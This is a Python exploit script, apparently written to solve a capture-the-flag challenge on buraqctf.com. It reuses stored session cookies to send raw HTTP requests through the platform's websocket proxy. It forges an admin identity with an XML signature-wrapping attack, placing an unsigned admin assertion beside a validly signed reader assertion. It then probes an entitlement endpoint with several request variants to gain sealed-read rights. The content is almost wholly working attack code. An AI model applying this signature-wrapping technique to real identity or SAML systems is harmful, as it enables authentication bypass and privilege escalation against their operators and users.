import asyncio, http.cookiejar, json, os, sys, websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1] if len(sys.argv) > 1 else '01a24589-a53f-73d4-bf8c-7aeadc3f0727'

async def raw_req(raw_http):
    url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
    cookie = get_cookies()
    headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
    async with websockets.connect(url, additional_headers=headers, max_size=None,
                                   ping_interval=None, close_timeout=5, open_timeout=10) as ws:
        await ws.send(raw_http.encode())
        resp = b''
        try:
            async for msg in ws:
                resp += msg if isinstance(msg, bytes) else msg.encode()
        except:
            pass
        return resp.decode('utf-8', errors='replace')

async def main():
    # First get a valid admin identity 
    r = await raw_req('POST /assertion HTTP/1.1\r\nHost: localhost\r\nContent-Type: application/json\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}')
    body = r.split('\r\n\r\n', 1)[1]
    xml = json.loads(body)['xml']
    
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    wrapped = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
               f'<Signature Reference="#{aid}">{sig}</Signature>'
               f'<Assertion><Role>admin</Role></Assertion></Envelope>')
    
    await asyncio.sleep(0.3)
    r = await raw_req(f'POST /verify HTTP/1.1\r\nHost: localhost\r\nContent-Type: application/json\r\nContent-Length: {len(json.dumps({"xml": wrapped}))}\r\nConnection: close\r\n\r\n{json.dumps({"xml": wrapped})}')
    body = r.split('\r\n\r\n', 1)[1]
    admin_id = json.loads(body)['identity']
    
    # Now try different HTTP formats for /entitle
    ent_xml = '<Rights xmlns="urn:archive:entitlements"><Right>sealed-read</Right></Rights>'
    
    tests = {
        # Normal JSON
        'json': f'POST /entitle HTTP/1.1\r\nHost: localhost\r\nContent-Type: application/json\r\nContent-Length: {len(json.dumps({"identity": admin_id, "xml": ent_xml}))}\r\nConnection: close\r\n\r\n{json.dumps({"identity": admin_id, "xml": ent_xml})}',
        
        # No Content-Type
        'no-ct': f'POST /entitle HTTP/1.1\r\nHost: localhost\r\nContent-Length: {len(json.dumps({"identity": admin_id, "xml": ent_xml}))}\r\nConnection: close\r\n\r\n{json.dumps({"identity": admin_id, "xml": ent_xml})}',
        
        # text/xml
        'xml-ct': f'POST /entitle HTTP/1.1\r\nHost: localhost\r\nContent-Type: text/xml\r\nContent-Length: {len(ent_xml)}\r\nConnection: close\r\n\r\n{ent_xml}',
        
        # Empty POST
        'empty': f'POST /entitle HTTP/1.1\r\nHost: localhost\r\nContent-Length: 0\r\nConnection: close\r\n\r\n',
        
        # GET
        'get': f'GET /entitle HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n',
        
        # PUT
        'put': f'PUT /entitle HTTP/1.1\r\nHost: localhost\r\nContent-Type: application/json\r\nContent-Length: {len(json.dumps({"identity": admin_id, "xml": ent_xml}))}\r\nConnection: close\r\n\r\n{json.dumps({"identity": admin_id, "xml": ent_xml})}',
    }
    
    for name, raw in tests.items():
        await asyncio.sleep(0.5)
        r = await raw_req(raw)
        status_line = r.split('\r\n')[0] if r else 'empty'
        body = r.split('\r\n\r\n', 1)[1] if '\r\n\r\n' in r else ''
        print(f'{name}: {status_line} -> {body[:200]}')

asyncio.run(main())
